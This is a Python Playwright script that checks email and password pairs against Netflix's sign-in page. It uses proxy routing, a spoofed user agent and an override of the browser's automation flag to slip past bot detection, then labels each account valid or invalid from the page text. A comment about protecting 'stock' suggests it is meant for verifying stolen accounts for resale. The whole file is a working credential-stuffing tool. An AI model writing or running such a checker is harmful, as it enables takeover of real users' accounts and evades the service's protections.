import os
from urllib.parse import urlparse
from playwright.async_api import async_playwright

PROXY_SERVER = os.environ.get("PROXY_SERVER", "").strip()
PROXY_USERNAME = os.environ.get("PROXY_USERNAME", "").strip()
PROXY_PASSWORD = os.environ.get("PROXY_PASSWORD", "").strip()


def _parse_proxy_config() -> dict | None:
    raw = PROXY_SERVER.strip()
    if not raw:
        return None

    # Support accidental "user:pass@host:port" or "http://user:pass@host:port" in PROXY_SERVER
    candidate = raw if "://" in raw else f"http://{raw}"
    parsed = urlparse(candidate)

    if parsed.hostname and parsed.port:
        scheme = parsed.scheme or "http"
        server = f"{scheme}://{parsed.hostname}:{parsed.port}"
        username = PROXY_USERNAME or (parsed.username or "")
        password = PROXY_PASSWORD or (parsed.password or "")
        cfg: dict[str, str] = {"server": server}
        if username:
            cfg["username"] = username
        if password:
            cfg["password"] = password
        return cfg

    cfg = {"server": raw}
    if PROXY_USERNAME:
        cfg["username"] = PROXY_USERNAME
    if PROXY_PASSWORD:
        cfg["password"] = PROXY_PASSWORD
    return cfg


async def _find_visible_input(page, selectors: list[str], timeout_ms: int = 8000):
    for sel in selectors:
        loc = page.locator(sel).first
        try:
            await loc.wait_for(state="visible", timeout=timeout_ms)
            return loc
        except Exception:
            continue
    return None


async def _submit_form(page) -> None:
    btn_selectors = [
        'button[type="submit"]',
        'button:has-text("Continue")',
        'button:has-text("Sign In")',
        'button:has-text("Next")',
        'button:has-text("Send Code")',
        'button:has-text("Send Sign-In Code")',
    ]
    for sel in btn_selectors:
        btn = page.locator(sel).first
        try:
            if await btn.count() > 0 and await btn.is_visible():
                await btn.click(timeout=5000)
                return
        except Exception:
            continue
    await page.keyboard.press("Enter")


async def _run_signin_attempt(p, email: str, password: str, proxy_cfg: dict | None) -> tuple[bool, str]:
    browser = await p.chromium.launch(
        headless=True,
        args=[
            "--no-sandbox",
            "--disable-setuid-sandbox",
            "--disable-dev-shm-usage",
            "--disable-gpu",
            "--no-zygote",
            "--disable-blink-features=AutomationControlled",
        ],
    )
    context = await browser.new_context(
        proxy=proxy_cfg,
        viewport={"width": 1366, "height": 768},
        locale="en-US",
        user_agent=(
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/131.0.0.0 Safari/537.36"
        ),
    )
    await context.add_init_script(
        "Object.defineProperty(navigator, 'webdriver', { get: () => undefined });"
    )
    page = await context.new_page()
    page.set_default_timeout(20000)

    try:
        print(f"[validator] Opening netflix.com/signin (proxy={'yes' if proxy_cfg else 'no'}) for {email}")
        await page.goto("https://www.netflix.com/signin", wait_until="domcontentloaded", timeout=30000)
        await page.wait_for_timeout(1500)

        email_input = await _find_visible_input(
            page,
            [
                'input[name="userLoginId"]',
                'input[data-uia="login-field"]',
                'input[autocomplete="email"]',
                'input[type="email"]',
                'input[type="text"]',
            ],
            timeout_ms=10000,
        )
        if not email_input:
            snippet = " ".join((await page.inner_text("body")).split())[:180]
            return False, f"No email field on {page.url} | {snippet}"

        await email_input.click()
        await email_input.fill(email)
        await _submit_form(page)
        await page.wait_for_timeout(2500)

        # Check if Netflix asks for password next
        pw_input = await _find_visible_input(
            page,
            [
                'input[name="password"]',
                'input[data-uia="password-field"]',
                'input[autocomplete="current-password"]',
                'input[type="password"]',
            ],
            timeout_ms=3500,
        )
        if pw_input and password:
            await pw_input.click()
            await pw_input.fill(password)
            await _submit_form(page)
            await page.wait_for_timeout(3000)

        current_url = page.url.lower()
        body_text = " ".join((await page.inner_text("body")).lower().split())

        invalid_markers = [
            "incorrect password",
            "wrong password",
            "sorry, we can't find an account",
            "can't find an account with this email",
            "no account found with this email",
            "doesn't match our records",
        ]
        if any(m in body_text for m in invalid_markers):
            return False, f"Invalid credentials on {current_url}"

        code_or_logged_in_markers = [
            "enter the code",
            "code we sent",
            "sign-in code",
            "verification code",
            "check your email",
            "check your phone",
            "send code",
            "who's watching?",
            "manage profiles",
            "add profile",
        ]
        if (
            any(path in current_url for path in ["/browse", "/youraccount", "/profiles", "/manageprofiles"])
            or any(m in body_text for m in code_or_logged_in_markers)
        ):
            return True, f"Valid / code sent ({current_url})"

        return False, f"Unclear page url={current_url} | text={body_text[:160]}"

    except Exception as e:
        return False, f"Error: {type(e).__name__}: {e}"
    finally:
        try:
            await context.close()
        except Exception:
            pass
        try:
            await browser.close()
        except Exception:
            pass


async def check_netflix_credentials(email: str, password: str) -> tuple[bool, str]:
    proxy_cfg = _parse_proxy_config()

    async with async_playwright() as p:
        ok, reason = await _run_signin_attempt(p, email, password, proxy_cfg)
        print(f"[validator] Result for {email}: ok={ok} reason={reason}")

        # If proxy connection/auth/timeout failed, retry once without proxy so proxy issues don't falsely kill stock
        if not ok and proxy_cfg and any(
            k in reason.lower() for k in ["proxy", "tunnel", "timeout", "err_"]
        ):
            print(f"[validator] Proxy failed ({reason}), retrying direct for {email}...")
            ok2, reason2 = await _run_signin_attempt(p, email, password, None)
            print(f"[validator] Direct retry result for {email}: ok={ok2} reason={reason2}")
            if ok2:
                return True, f"{reason2} (after proxy fallback)"
            return False, f"Proxy: {reason} | Direct: {reason2}"

        return ok, reason
